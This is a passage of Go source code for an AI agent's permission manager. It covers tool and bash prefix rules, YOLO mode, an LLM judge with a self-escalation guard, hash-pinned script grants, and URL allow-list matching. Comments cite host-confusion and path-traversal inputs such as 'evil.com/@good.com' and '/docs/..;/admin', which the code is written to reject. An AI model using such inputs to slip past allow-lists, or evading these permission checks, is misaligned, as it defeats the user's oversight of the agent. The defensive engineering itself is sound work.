// tool key inside the window is still overwritten by the restore (last write
// wins); the window is the tool calls themselves.
func (pm *PermissionManager) RunWithTemporaryUserAllow(tool string, fn func() error) error {
	if pm == nil || tool == "" || fn == nil {
		if fn != nil {
			return fn()
		}
		return nil
	}
	pm.tempAllowMu.Lock()
	ta := pm.tempAllows[tool]
	if ta == nil {
		ta = &temporaryAllow{}
		ta.prevLevel, ta.hadLevel = pm.rules.get(tool)
		ta.prevConfirmed, ta.hadConfirmed = pm.userConfirmedRules.get(tool)
		if pm.tempAllows == nil {
			pm.tempAllows = make(map[string]*temporaryAllow)
		}
		pm.tempAllows[tool] = ta
		pm.SetUserConfirmedRule(tool, PermissionAllow)
	}
	ta.holders++
	pm.tempAllowMu.Unlock()

	defer func() {
		pm.tempAllowMu.Lock()
		defer pm.tempAllowMu.Unlock()
		ta.holders--
		if ta.holders > 0 {
			return
		}
		delete(pm.tempAllows, tool)
		pm.rules.mutate(func(m map[string]PermissionLevel) {
			if ta.hadLevel {
				m[tool] = ta.prevLevel
			} else {
				delete(m, tool)
			}
		})
		pm.userConfirmedRules.mutate(func(m map[string]bool) {
			if ta.hadConfirmed {
				m[tool] = ta.prevConfirmed
			} else {
				delete(m, tool)
			}
		})
	}()
	return fn()
}

func (pm *PermissionManager) SetBashPrefixRule(prefix string, level PermissionLevel) {
	// Validate first (and share the same checks the HTTP write paths run) so the
	// git-allow case is rejected here for the same reason it is reported there.
	if ValidateBashPrefixRule(prefix, level) != nil {
		return
	}
	prefix = strings.TrimSpace(prefix)
	pm.mutateBashPrefixes(func(rules map[string]PermissionLevel) {
		rules[prefix] = level
	})
}

// RemoveBashPrefixRule deletes a user bash prefix rule entirely (it is not
// downgraded to "ask"). It reports whether a rule was actually removed, so a
// caller can distinguish a delete from a no-op. Removing an absent prefix, an
// internal in-root key, or an empty prefix is a no-op.
func (pm *PermissionManager) RemoveBashPrefixRule(prefix string) bool {
	prefix = strings.TrimSpace(prefix)
	if prefix == "" || strings.HasPrefix(prefix, bashInRootPersistPrefix) {
		return false
	}
	removed := false
	pm.mutateBashPrefixes(func(rules map[string]PermissionLevel) {
		if _, ok := rules[prefix]; ok {
			delete(rules, prefix)
			removed = true
		}
	})
	return removed
}

func (pm *PermissionManager) BashAutoAllowPrefixes() []string {
	result := make([]string, 0, len(pm.bashAutoAllow.load()))
	for k, v := range pm.bashAutoAllow.load() {
		if strings.HasPrefix(k, bashInRootPersistPrefix) {
			continue
		}
		if v {
			result = append(result, k)
		}
	}
	return result
}

// ExtraBashAutoAllowPrefixes returns auto-allow prefixes that were granted
// beyond the built-in default set (e.g. via config or in-session "allow"),
// sorted for stable display. The built-in defaults are excluded because they
// are always allowed and only add noise to the sidebar.
func (pm *PermissionManager) ExtraBashAutoAllowPrefixes() []string {
	result := make([]string, 0)
	for k, v := range pm.bashAutoAllow.load() {
		if !v {
			continue
		}
		if strings.HasPrefix(k, bashInRootPersistPrefix) {
			continue
		}
		if bashAutoAllowPrefixes[k] {
			continue // built-in default — already allowed
		}
		result = append(result, k)
	}
	sort.Strings(result)
	return result
}

func (pm *PermissionManager) SetBashAutoAllowPrefix(prefix string, enabled bool) {
	if strings.TrimSpace(prefix) == "" {
		return
	}
	if enabled {
		pm.bashAutoAllow.mutate(func(m map[string]bool) { m[prefix] = true })
		if _, ok := pm.bashPrefixModes.get(prefix); !ok {
			pm.bashPrefixModes.mutate(func(m map[string]string) { m[prefix] = bashPrefixModeReadOnly })
		}
		return
	}
	pm.bashAutoAllow.mutate(func(m map[string]bool) { delete(m, prefix) })
}

func (pm *PermissionManager) BashPrefixModes() map[string]string {
	result := make(map[string]string, len(pm.bashPrefixModes.load()))
	for k, v := range pm.bashPrefixModes.load() {
		if strings.HasPrefix(k, bashInRootPersistPrefix) {
			continue
		}
		result[k] = v
	}
	return result
}

func (pm *PermissionManager) SetBashPrefixMode(prefix, mode string) bool {
	if strings.TrimSpace(prefix) == "" {
		return false
	}
	if mode != bashPrefixModeReadOnly && mode != bashPrefixModeMutating && mode != bashPrefixModeNever {
		return false
	}
	pm.bashPrefixModes.mutate(func(m map[string]string) { m[prefix] = mode })
	if _, ok := pm.bashAutoAllow.get(prefix); !ok && mode != bashPrefixModeNever {
		pm.bashAutoAllow.mutate(func(m map[string]bool) { m[prefix] = true })
	}
	return true
}

func (pm *PermissionManager) SetMode(mode PermissionMode) {
	switch mode {
	case PermissionModeNormal, PermissionModeYOLO, PermissionModeLocked, PermissionModeSandbox:
		pm.mode = mode
		// The auto-permission flag is independent of the mode: entering YOLO
		// must not switch the judge off, and leaving YOLO must not leave it off.
		// Decide returns the self-escalation guard and dangerous-rm asks ABOVE
		// the YOLO shortcut, so with auto on those still reach the judge, not the
		// human. The flag stays exactly as the user last set it.
	}
}

// SetAutoPermissionEnabled toggles the LLM auto-permission layer at runtime.
// The flag is independent of the mode: YOLO neither clears it on entry nor
// refuses it on enable, and leaving YOLO keeps it as it was. In YOLO the judge
// sees the asks Decide returns ABOVE the YOLO shortcut that it may decide (the
// self-escalation guard, dangerous rm), never ordinary YOLO calls. Callers that
// want the judge off in YOLO must turn it off explicitly (the TUI cycle does).
func (pm *PermissionManager) SetAutoPermissionEnabled(enabled bool) {
	if pm == nil {
		return
	}
	pm.autoPermissionEnabled.Store(enabled)
}

// AutoPermissionEnabled reports whether the LLM auto-permission layer is
// currently engaged. Returns false when pm is nil.
func (pm *PermissionManager) AutoPermissionEnabled() bool {
	if pm == nil {
		return false
	}
	return pm.autoPermissionEnabled.Load()
}

// SetAutoPermissionConfig replaces the live auto-permission config — the enabled
// flag plus the judge model/prompt/budgets, the relaxed concern set and the
// persisted grant list (the interpreter matcher reads Grants from here). It is
// safe to call on a running agent: the config pointer and enabled flag are
// atomics, so a process-wide Settings PUT can update every live agent while a
// turn's judge reads it, with no torn read. Writers always replace the pointer;
// the stored struct is never mutated in place.
//
// A nil cfg disables the layer (the zero value means "nothing relaxed, nothing
// configured"), matching LoadFromOcode's previous behavior.
func (pm *PermissionManager) SetAutoPermissionConfig(cfg *config.AutoPermissionConfig) {
	if pm == nil {
		return
	}
	if cfg == nil {
		pm.autoConfig.Store(nil)
		pm.SetAutoPermissionEnabled(false)
		return
	}
	cp := *cfg
	cp.RelaxedConcerns = append([]string(nil), cfg.RelaxedConcerns...)
	cp.Grants = append([]config.AutoGrant(nil), cfg.Grants...)
	pm.autoConfig.Store(&cp)
	pm.SetAutoPermissionEnabled(cp.Enabled)
}

// AutoPermissionConfig returns the live auto-permission config, or nil when the
// layer has no config. The returned pointer must be treated as immutable —
// writers replace it via SetAutoPermissionConfig rather than mutating fields.
func (pm *PermissionManager) AutoPermissionConfig() *config.AutoPermissionConfig {
	if pm == nil {
		return nil
	}
	return pm.autoConfig.Load()
}

// AddAutoGrant records a derived interpreter grant in the in-memory matcher set.
// The session layer is responsible for the durable save; this only keeps the
// live manager in sync so repeats within the session match without re-consulting
// the model. The grant list lives inside the atomic config, so this is a
// copy-on-write replace like SetAutoPermissionConfig.
func (pm *PermissionManager) AddAutoGrant(g config.AutoGrant) {
	if pm == nil {
		return
	}
	var cp config.AutoPermissionConfig
	if cur := pm.autoConfig.Load(); cur != nil {
		cp = *cur
	}
	cp.Grants = append(append([]config.AutoGrant(nil), cp.Grants...), g)
	pm.autoConfig.Store(&cp)
}

// RemoveAutoGrant drops the interpreter grant at the given index from the
// in-memory matcher set. Out of range is a no-op returning false. Used by
// the settings revoke path so a deletion takes effect immediately in live
// agents.
func (pm *PermissionManager) RemoveAutoGrant(index int) bool {
	if pm == nil {
		return false
	}
	cur := pm.autoConfig.Load()
	if cur == nil || index < 0 || index >= len(cur.Grants) {
		return false
	}
	cp := *cur
	cp.Grants = append([]config.AutoGrant(nil), cur.Grants...)
	cp.Grants = append(cp.Grants[:index], cp.Grants[index+1:]...)
	pm.autoConfig.Store(&cp)
	return true
}

// interpreterScriptGrant validates command and builds the exact grant that
// PersistInterpreterScriptGrant saves, without writing anything. The
// availability gate and the persistence path share this one check so the
// dialog offers only grants that can actually be stored.
func (pm *PermissionManager) interpreterScriptGrant(command string) (config.AutoGrant, error) {
	if pm == nil {
		return config.AutoGrant{}, fmt.Errorf("no permission manager")
	}
	ie, ok := classifyInterpreterExecution(command, pm.effectiveActiveWorkDir())
	if !ok || ie.SourceMode != "script_file" {
		return config.AutoGrant{}, fmt.Errorf("only script-file interpreter runs can be saved as an always-allow grant")
	}
	if ie.Entrypoint == "" || !pm.IsPathWithinAllowedRoots(ie.Entrypoint) {
		return config.AutoGrant{}, fmt.Errorf("script %q is outside the allowed roots", ie.Entrypoint)
	}
	cwd := pm.effectiveActiveWorkDir()
	resolved := resolvedInterpreterEntrypoint(ie, cwd)
	if isUnderTempDir(resolved) {
		return config.AutoGrant{}, fmt.Errorf("script %q is under the temp dir; move it into the project before granting (temp grants evaporate)", resolved)
	}
	info, err := os.Stat(resolved)
	if err != nil {
		return config.AutoGrant{}, fmt.Errorf("read script %q: %w", resolved, err)
	}
	if info.Size() > maxInterpreterSourceBytes {
		return config.AutoGrant{}, fmt.Errorf("script %q exceeds %d bytes", resolved, maxInterpreterSourceBytes)
	}
	data, err := os.ReadFile(resolved)
	if err != nil {
		return config.AutoGrant{}, fmt.Errorf("read script %q: %w", resolved, err)
	}
	if _, valid := sanitizeSource(string(data)); !valid {
		return config.AutoGrant{}, fmt.Errorf("script %q is binary or not valid UTF-8", resolved)
	}
	return config.AutoGrant{
		Kind:              "interpreter_exact",
		Language:          ie.Language,
		SourceMode:        ie.SourceMode,
		NormalizedCommand: normalizeGrantCommand(command),
		EntrypointPath:    resolved,
		EntrypointSHA256:  hashBytes(data),
		CWD:               cwd,
	}, nil
}

// PersistInterpreterScriptGrant turns a user's "always allow" on a
// bash.interpreter.<lang> ask into an exact grant keyed to the script that was
// approved (language, normalized command, resolved path, cwd, sha256 of the
// file). A blanket per-language prefix rule is never stored: Decide routes every
// interpreter execution through the judge and the effect verifier, so such a
// rule would be written and never read. Only script_file executions can be
// saved; heredoc and inline-eval source is transient, so the caller must tell
// the user the approval covers this call only. save performs the durable write.
func (pm *PermissionManager) PersistInterpreterScriptGrant(command string, save func(config.AutoGrant) error) error {
	return pm.persistInterpreterScriptGrant(command, "", save)
}

// PersistInterpreterScriptGrantIfUnchanged is PersistInterpreterScriptGrant
// for an ask that carried the approved script hash: it refuses to save when the
// file changed between the ask and the decision. An empty expectedSHA256 keeps
// the legacy (unhashed ask) behavior.
func (pm *PermissionManager) PersistInterpreterScriptGrantIfUnchanged(command, expectedSHA256 string, save func(config.AutoGrant) error) error {
	return pm.persistInterpreterScriptGrant(command, expectedSHA256, save)
}

func (pm *PermissionManager) persistInterpreterScriptGrant(command, expectedSHA256 string, save func(config.AutoGrant) error) error {
	grant, err := pm.interpreterScriptGrant(command)
	if err != nil {
		return err
	}
	if expectedSHA256 != "" && grant.EntrypointSHA256 != expectedSHA256 {
		return fmt.Errorf("script %q changed since the approval; approve again", grant.EntrypointPath)
	}
	if err := save(grant); err != nil {
		return err
	}
	pm.AddAutoGrant(grant)
	return nil
}

// normalizeGrantCommand canonicalizes a shell command enough for exact grant
// matching: trim outer whitespace and collapse shell-token whitespace while
// preserving argument order.
func normalizeGrantCommand(command string) string {
	command = strings.TrimSpace(command)
	if command == "" {
		return ""
	}
	return strings.Join(splitShellFields(command), " ")
}

// resolvedInterpreterEntrypoint returns the absolute, symlink-resolved path for
// a classified interpreter execution's source file, or "" when no path can be
// resolved.
func resolvedInterpreterEntrypoint(ie *InterpreterExec, workDir string) string {
	if ie == nil || ie.Entrypoint == "" {
		return ""
	}
	full := ie.Entrypoint
	if !filepath.IsAbs(full) && workDir != "" {
		full = filepath.Join(workDir, full)
	}
	if resolved, err := filepath.EvalSymlinks(full); err == nil {
		full = resolved
	}
	return filepath.Clean(full)
}

// isUnderTempDir reports whether path lives under the OS temp directory.
func isUnderTempDir(path string) bool {
	if path == "" {
		return false
	}
	tmp := filepath.Clean(os.TempDir())
	p := filepath.Clean(path)
	if p == tmp {
		return true
	}
	rel, err := filepath.Rel(tmp, p)
	if err != nil {
		return false
	}
	return rel != ".." && !strings.HasPrefix(rel, ".."+string(filepath.Separator))
}

// MatchInterpreterGrant reports whether a persisted exact grant authorizes this
func (pm *PermissionManager) MatchInterpreterGrant(ie *InterpreterExec, sourceHash string, allowDestructive bool) bool {
	if pm == nil || ie == nil || sourceHash == "" {
		return false
	}
	if ie.SourceMode == "heredoc" || ie.SourceMode == "inline_eval" {
		return false
	}
	normalizedCommand := normalizeGrantCommand(ie.RawCommand)
	cwd := pm.effectiveActiveWorkDir()
	resolvedPath := resolvedInterpreterEntrypoint(ie, cwd)
	var grants []config.AutoGrant
	if cfg := pm.autoConfig.Load(); cfg != nil {
		grants = cfg.Grants
	}
	for _, g := range grants {
		if g.Kind != "interpreter_exact" || g.Language != ie.Language || g.SourceMode != ie.SourceMode {
			continue
		}
		if g.EntrypointSHA256 != sourceHash {
			continue
		}
		if g.NormalizedCommand != "" && g.NormalizedCommand != normalizedCommand {
			continue
		}
		if g.EntrypointPath != "" && g.EntrypointPath != resolvedPath {
			continue
		}
		if g.CWD != "" && g.CWD != cwd {
			continue
		}
		// Destructive grants require the current policy to permit destructive
		// auto-approval; otherwise fall through to human Ask.
		if g.Destructive && !allowDestructive {
			continue
		}
		return true
	}
	return false
}

// SetWorkDir moves the manager to a new project root. A new project invalidates
// any active cwd recorded for the old one, so it is cleared here.
func (pm *PermissionManager) SetWorkDir(path string) {
	pm.workDir = filepath.Clean(path)
	pm.activeCwdMu.Lock()
	pm.activeCwd = ""
	pm.activeCwdMu.Unlock()
	pm.LoadClaudePermissions(pm.workDir)
}

// ReloadProjectExtraAllowedPaths loads the per-project extra allowed dirs for
// root (walking up from a subfolder to its project settings file) and replaces
// this manager's list. A read error fails toward fewer grants (ask), never
// toward a stale project's roots; the error is logged because it is otherwise
// silent. Kept separate from SetWorkDir so NewAgent's initial cwd setup cannot
// pull a process-cwd project's extras into an agent whose real workdir differs.
func (pm *PermissionManager) ReloadProjectExtraAllowedPaths(root string) {
	if pm == nil {
		return
	}
	extraPaths, err := config.LoadProjectExtraAllowedPaths(root)
	if err != nil {
		log.Printf("permission: load project extra_allowed_paths for %q: %v", root, err)
		pm.SetExtraAllowedPaths(nil)
		return
	}
	pm.SetExtraAllowedPaths(extraPaths)
}

// SetExtraAllowedPaths replaces this manager's per-project extra allowed roots.
// The runtime tool-confinement layer receives the same list through the tool
// context (Agent.handleToolCallWithContext).
func (pm *PermissionManager) SetExtraAllowedPaths(paths []string) {
	if pm == nil {
		return
	}
	pm.extraRootsMu.Lock()
	normalized := make([]string, 0, len(paths))
	seen := make(map[string]struct{}, len(paths))
	for _, p := range paths {
		root := p
		if nr, ok := tool.NormalizeRootPath(p); ok {
			root = nr
		}
		if root == "" {
			continue
		}
		if _, dup := seen[root]; dup {
			continue
		}
		seen[root] = struct{}{}
		normalized = append(normalized, root)
	}
	pm.extraAllowedRoots = normalized
	pm.extraAllowedRootsSet = true
	pm.extraRootsMu.Unlock()
}

// configuredExtraRoots returns the explicit per-project extra roots and whether
// they were configured. An unconfigured manager keeps the legacy global fallback
// for tests and non-agent helpers.
func (pm *PermissionManager) configuredExtraRoots() ([]string, bool) {
	if pm == nil {
		return nil, false
	}
	pm.extraRootsMu.RLock()
	defer pm.extraRootsMu.RUnlock()
	if !pm.extraAllowedRootsSet {
		return nil, false
	}
	return append([]string(nil), pm.extraAllowedRoots...), true
}

// ExtraAllowedPaths returns the effective extra allowed roots for this manager:
// its per-project list when configured, else the legacy process-global list.
func (pm *PermissionManager) ExtraAllowedPaths() []string {
	if roots, ok := pm.configuredExtraRoots(); ok {
		return roots
	}
	return tool.PersistentExtraAllowedRoots()
}

// SetActiveCwd records the chat's working directory, a subfolder of workDir.
// Relative paths and bash commands in tool calls resolve from it (see relBase);
// containment, trust, snapshots and rule keys stay on workDir. Empty clears it.
func (pm *PermissionManager) SetActiveCwd(path string) {
	pm.activeCwdMu.Lock()
	defer pm.activeCwdMu.Unlock()
	pm.activeCwd = path
}

// activeCwdValue returns the raw active cwd ("" when none is set).
func (pm *PermissionManager) activeCwdValue() string {
	pm.activeCwdMu.Lock()
	defer pm.activeCwdMu.Unlock()
	return pm.activeCwd
}

// relBase is the directory a relative path or bash command in a tool call
// resolves against: the active cwd when one is set, else the project root. It
// never falls back to the process cwd, so with no active cwd and an empty
// workDir a relative path stays relative, exactly as before the feature.
func (pm *PermissionManager) relBase() string {
	if cwd := pm.activeCwdValue(); cwd != "" {
		return cwd
	}
	return pm.workDir
}

// effectiveActiveWorkDir returns activeCwd when set, else effectiveWorkDir.
func (pm *PermissionManager) effectiveActiveWorkDir() string {
	if cwd := pm.activeCwdValue(); cwd != "" {
		return cwd
	}
	return pm.effectiveWorkDir()
}

// effectiveWorkDir is the session working directory (SetWorkDir) or, when none
// was set, the process cwd. Desktop/web sessions never chdir the process, so
// anything cwd-relative in the permission path must go through this.
func (pm *PermissionManager) effectiveWorkDir() string {
	if pm.workDir != "" {
		return pm.workDir
	}
	return safeGetwd()
}

func (pm *PermissionManager) SetWebfetchDomain(domain string, level PermissionLevel) {
	if validPermissionLevel(level) {
		pm.webfetchDomains.mutate(func(m map[string]PermissionLevel) { m[domain] = level })
	}
}

// AllowedWebfetchDomains returns the domains the user has explicitly allowed
// this session, sorted for a stable judge state. Only explicit allows are
// reported: a cached Deny is not a vouched-for destination, and including it
// would read to the egress guardrail as permission. The set is in-memory and
// per-session — a domain appears here only after an "always allow" click.
func (pm *PermissionManager) AllowedWebfetchDomains() []string {
	if pm == nil || len(pm.webfetchDomains.load()) == 0 {
		return nil
	}
	out := make([]string, 0, len(pm.webfetchDomains.load()))
	for domain, level := range pm.webfetchDomains.load() {
		if level == PermissionAllow {
			out = append(out, domain)
		}
	}
	sort.Strings(out)
	return out
}

// NormalizeAllowedHost reduces a user-entered host, or a full URL, to the form
// the allowed-hosts list stores: a lower-case host, with no scheme, userinfo,
// port, query, fragment or trailing dot, optionally followed by a path prefix
// such as "example.com/docs". A leading "*." is kept so a wildcard entry stays
// a wildcard. The path keeps its case and is cleaned with path.Clean; a path of
// "/" or none gives a host-only entry. It returns "" when nothing usable
// remains: a bare "*" or "*." (which would allow every host), a path containing
// "*", or no host at all.
func NormalizeAllowedHost(s string) string {
	raw := strings.TrimSpace(s)
	// A scheme is stripped only when nothing before "://" is a path, query or
	// fragment delimiter. Otherwise a URL inside an entry's query, such as
	// "example.com/docs?next=https://evil.com", would replace the host.
	if i := strings.Index(raw, "://"); i >= 0 && !strings.ContainsAny(raw[:i], "/?#") {
		raw = raw[i+3:]
	}
	// The host ends at the first "/", "?" or "#". Userinfo and the port are read
	// from the host part only, so an "@" in the path ("evil.com/@good.com")
	// cannot move the host to the path's side.
	hostPart, rest := raw, ""
	if i := strings.IndexAny(raw, "/?#"); i >= 0 {
		hostPart, rest = raw[:i], raw[i:]
	}
	pathPart := ""
	if strings.HasPrefix(rest, "/") {
		pathPart = rest
		if i := strings.IndexAny(pathPart, "?#"); i >= 0 {
			pathPart = pathPart[:i]
		}
	}
	h := strings.ToLower(hostPart)
	if i := strings.LastIndex(h, "@"); i >= 0 {
		h = h[i+1:]
	}
	wildcard := strings.HasPrefix(h, "*.")
	if wildcard {
		h = h[2:]
	}
	if strings.HasPrefix(h, "[") {
		// Bracketed IPv6 literal, optionally followed by a port: [::1]:8080.
		end := strings.Index(h, "]")
		if end < 0 {
			return ""
		}
		h = h[1:end]
	} else if strings.Count(h, ":") == 1 {
		h = h[:strings.Index(h, ":")]
	}
	h = strings.TrimSuffix(h, ".")
	if h == "" || strings.Contains(h, "*") || strings.Contains(pathPart, "*") {
		return ""
	}
	entry := h
	if wildcard {
		entry = "*." + h
	}
	if p := cleanAllowedPath(pathPart); p != "" {
		entry += p
	}
	return entry
}

// cleanAllowedPath returns the canonical form of an allowed-hosts path prefix:
// path.Clean, so "/docs/" and "/docs" are one entry and "/a/../b" is "/b". It
// returns "" for no path or for the root, which make a host-only entry.
func cleanAllowedPath(p string) string {
	if p == "" {
		return ""
	}
	c := path.Clean(p)
	if c == "/" || c == "." {
		return ""
	}
	return c
}

// splitAllowedEntry splits a normalised allowed-hosts entry into its host and
// path parts. The path is "" for a host-only entry, and otherwise starts with "/".
func splitAllowedEntry(entry string) (host, p string) {
	host, rest, found := strings.Cut(entry, "/")
	if !found {
		return host, ""
	}
	return host, "/" + rest
}

// allowedHostMatches reports whether the normalised host h matches an entry's
// host part: exactly, or as any subdomain for a "*." wildcard.
func allowedHostMatches(entryHost, h string) bool {
	if strings.HasPrefix(entryHost, "*.") {
		suffix := entryHost[1:] // ".example.com"
		return len(h) > len(suffix) && strings.HasSuffix(h, suffix)
	}
	return h == entryHost
}

// SetAllowedHosts replaces the allowed-hosts list. Entries are normalised, and
// any that normalise to nothing are dropped. It is replace, not merge, so the
// list always matches what was last saved.
func (pm *PermissionManager) SetAllowedHosts(hosts []string) {
	if pm == nil {
		return
	}
	next := make(map[string]bool, len(hosts))
	for _, raw := range hosts {
		if h := NormalizeAllowedHost(raw); h != "" {
			next[h] = true
		}
	}
	pm.allowedHosts.set(next)
}

// AllowedHosts returns the allowed-hosts list, sorted for a stable judge state.
func (pm *PermissionManager) AllowedHosts() []string {
	if pm == nil {
		return nil
	}
	return sortedBoolKeys(pm.allowedHosts.load())
}

// sortedBoolKeys returns the sorted keys of a normalised host/URL entry set, or
// nil when empty, for a stable judge state and API reply.
func sortedBoolKeys(m map[string]bool) []string {
	if len(m) == 0 {
		return nil
	}
	out := make([]string, 0, len(m))
	for h := range m {
		out = append(out, h)
	}
	sort.Strings(out)
	return out
}

// SetContentGuardAllowedURLs replaces permissions.content_guard.allowed_urls.
// Entries use the same normalisation as allowed_hosts; replace, not merge.
func (pm *PermissionManager) SetContentGuardAllowedURLs(urls []string) {
	if pm == nil {
		return
	}
	next := make(map[string]bool, len(urls))
	for _, raw := range urls {
		if h := NormalizeAllowedHost(raw); h != "" {
			next[h] = true
		}
	}
	pm.contentGuardAllowedURLs.set(next)
}

// ContentGuardAllowedURLs returns the content-guard allowed URL list, sorted.
func (pm *PermissionManager) ContentGuardAllowedURLs() []string {
	if pm == nil {
		return nil
	}
	return sortedBoolKeys(pm.contentGuardAllowedURLs.load())
}

// ContentGuardURLAllowed reports whether rawURL is covered by the content-guard
// allowed URL list. It uses the same host, wildcard and plain path-prefix rules
// as URLAllowed and fails closed on non-http(s), malformed or non-plain paths.
func (pm *PermissionManager) ContentGuardURLAllowed(rawURL string) bool {
	if pm == nil {
		return false
	}
	return urlAllowedBy(pm.contentGuardAllowedURLs.load(), rawURL)
}

// SetContentGuardBrowserEnabled toggles the browser content guardrail. The
// default (zero value, and a nil manager) is enabled.
func (pm *PermissionManager) SetContentGuardBrowserEnabled(enabled bool) {
	if pm == nil {
		return
	}
	pm.contentGuardBrowserDisabled.Store(!enabled)
}

// ContentGuardBrowserEnabled reports whether the browser content guardrail is
// on. A nil manager returns true (the default).
func (pm *PermissionManager) ContentGuardBrowserEnabled() bool {
	return pm == nil || !pm.contentGuardBrowserDisabled.Load()
}

// HostAllowed reports whether host is on the allowed-hosts list. Matching is
// case-insensitive and ignores any port. A "*.example.com" entry matches any
// subdomain, such as a.example.com or a.b.example.com, but not example.com.
// Only host-only entries count: a path entry such as "example.com/docs" does
// not allow the bare host (see URLAllowed). A nil manager allows nothing.
func (pm *PermissionManager) HostAllowed(host string) bool {
	if pm == nil {
		return false
	}
	h := NormalizeAllowedHost(host)
	if h == "" || strings.Contains(h, "/") || strings.HasPrefix(h, "*.") {
		return false
	}
	for entry := range pm.allowedHosts.load() {
		entryHost, entryPath := splitAllowedEntry(entry)
		if entryPath == "" && allowedHostMatches(entryHost, h) {
			return true
		}
	}
	return false
}

// URLAllowed reports whether rawURL is covered by the allowed-hosts list. A
// host-only entry covers every path on that host. A path entry such as
// "example.com/docs" covers that path and anything below it, on a segment
// boundary: /docs, /docs/ and /docs/a/b match, while /docsx, /doc and /Docs do
// not. A path entry matches only a plain path: one with no percent-encoding,
// ";", "\", dot segments or doubled slashes. Any other path is not covered by a
// path entry, because a server may parse it differently from Go and route
// /docs/..;/admin or /docs/%252e%252e/admin to another path. Such a URL takes
// the normal permission and judge path. This rejects legitimately
// percent-encoded paths under a prefix too, by design. A host-only entry still
// covers them. Only http and https URLs are covered. A URL that does not parse,
// has no host, or contains a backslash is not: a browser reads "\" as "/", so
// such a URL could name one path to this check and another to the server. A nil
// manager allows nothing.
func (pm *PermissionManager) URLAllowed(rawURL string) bool {
	if pm == nil {
		return false
	}
	return urlAllowedBy(pm.allowedHosts.load(), rawURL)
}

// urlAllowedBy matches rawURL against one normalised host/URL-prefix entry set
// using the URLAllowed rules. Shared by URLAllowed and ContentGuardURLAllowed so
// the two lists cannot drift.
func urlAllowedBy(entries map[string]bool, rawURL string) bool {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
		return false
	}
	if strings.Contains(rawURL, `\`) || strings.Contains(u.Path, `\`) {
		return false
	}
	h := NormalizeAllowedHost(u.Hostname())
	if h == "" {
		return false
	}
	reqPath := "/"
	if u.Path != "" {
		reqPath = path.Clean(u.Path)
	}
	plain := urlPathIsPlain(u.EscapedPath())
	for entry := range entries {
		entryHost, entryPath := splitAllowedEntry(entry)
		if !allowedHostMatches(entryHost, h) {
			continue
		}
		if entryPath == "" {
			return true
		}
		if plain && (reqPath == entryPath || strings.HasPrefix(reqPath, entryPath+"/")) {
			return true
		}
	}
	return false
}

// urlPathIsPlain reports whether an escaped URL path is plain enough for a path
// entry to match: empty or "/", or a path with no "%", ";" or "\", no "." or
// ".." segment and no doubled slash. One trailing slash is allowed.
func urlPathIsPlain(raw string) bool {
	if raw == "" {
		return true
	}
	if strings.ContainsAny(raw, `%;\`) || strings.Contains(raw, "//") {
		return false
	}
	trimmed := raw
	if len(trimmed) > 1 {
		trimmed = strings.TrimSuffix(trimmed, "/")
	}
	return path.Clean(trimmed) == trimmed
}

func (pm *PermissionManager) Mode() PermissionMode {
	if pm.mode == "" {
		return PermissionModeNormal
	}
	return pm.mode
}

func (pm *PermissionManager) Clone() *PermissionManager {
	if pm == nil {
		return nil
	}

	clone := &PermissionManager{
		mode:    pm.Mode(),
		workDir: pm.workDir,
		// Raw value: a pinned effective dir would stop a clone following a
		// later SetWorkDir when no active cwd is set.
		activeCwd:       pm.activeCwdValue(),
		claudeBashAllow: append([]string(nil), pm.claudeBashAllow...),
		claudeBashAsk:   append([]string(nil), pm.claudeBashAsk...),
	}
	if roots, ok := pm.configuredExtraRoots(); ok {
		clone.extraAllowedRoots = roots
		clone.extraAllowedRootsSet = true
	}
	clone.autoPermissionEnabled.Store(pm.autoPermissionEnabled.Load())
	clone.autoConfig.Store(pm.autoConfig.Load())
	// Every rule table gets its OWN copy-on-write store: sharing one map between
	// two managers would mean both mutating it, which is the hazard the swap
	// exists to remove. A clone is a point-in-time snapshot, so writes made after
	// the clone do not appear in it.
	clone.rules.set(pm.rules.load())
	clone.userConfirmedRules.set(pm.userConfirmedRules.load())
	clone.patterns.set(pm.patterns.load())
	clone.webfetchDomains.set(pm.webfetchDomains.load())
	clone.allowedHosts.set(pm.allowedHosts.load())
	clone.contentGuardAllowedURLs.set(pm.contentGuardAllowedURLs.load())
	clone.contentGuardBrowserDisabled.Store(pm.contentGuardBrowserDisabled.Load())
	clone.bashPrefixes.set(pm.bashPrefixSnapshot())
	// The auto-allow and mode tables drop the internal in-root keys; the user
	// tables keep everything (bashPrefixes filters them at read time).
	cloneBashAutoAllow := make(map[string]bool, len(pm.bashAutoAllow.load()))
	for k, v := range pm.bashAutoAllow.load() {
		if strings.HasPrefix(k, bashInRootPersistPrefix) {
			continue
		}
		cloneBashAutoAllow[k] = v
	}
	clone.bashAutoAllow.set(cloneBashAutoAllow)
	cloneBashPrefixModes := make(map[string]string, len(pm.bashPrefixModes.load()))
	for k, v := range pm.bashPrefixModes.load() {
		if strings.HasPrefix(k, bashInRootPersistPrefix) {
			continue
		}
		cloneBashPrefixModes[k] = v
	}
	clone.bashPrefixModes.set(cloneBashPrefixModes)
	// Inner slices copied too: the clone's table would otherwise share backing
	// arrays with a snapshot the original can still append into.
	clonePathPatterns := make(map[string][]pathPatternEntry, len(pm.pathPatterns.load()))
	for toolName, entries := range pm.pathPatterns.load() {
		clonePathPatterns[toolName] = append([]pathPatternEntry(nil), entries...)
	}
	clone.pathPatterns.set(clonePathPatterns)
	if pm.claudeBareAsk != nil {
		clone.claudeBareAsk = make(map[string]bool, len(pm.claudeBareAsk))
		for k, v := range pm.claudeBareAsk {
			clone.claudeBareAsk[k] = v
		}
	}
	return clone
}

func (pm *PermissionManager) Rules() map[string]PermissionLevel {
	result := make(map[string]PermissionLevel)
	for k, v := range pm.rules.load() {
		result[k] = v
	}
	for _, p := range pm.patterns.load() {
		result[p.pattern] = p.level
	}
	return result
}

func (pm *PermissionManager) BashPrefixRules() map[string]PermissionLevel {
	result := make(map[string]PermissionLevel)
	for k, v := range pm.bashPrefixSnapshot() {
		if strings.HasPrefix(k, bashInRootPersistPrefix) {
			continue
		}
		result[k] = v
	}
	return result
}

func (pm *PermissionManager) matchBashPrefixRule(cmdWords []string, level PermissionLevel) (string, bool) {
	if len(cmdWords) == 0 {
		return "", false
	}
	if level == PermissionDeny {
		// A ban must also catch the wrapped forms ("env git stash",
		// "bash -c 'git stash'", "/usr/bin/git stash"): match every command
		// the fragment really runs. Allow-level matching stays literal.
		for _, words := range effectiveCommandWords(cmdWords) {
			if prefix, ok := pm.matchBashPrefixRuleWords(words, level); ok {
				return prefix, true
			}
		}
		return "", false
	}
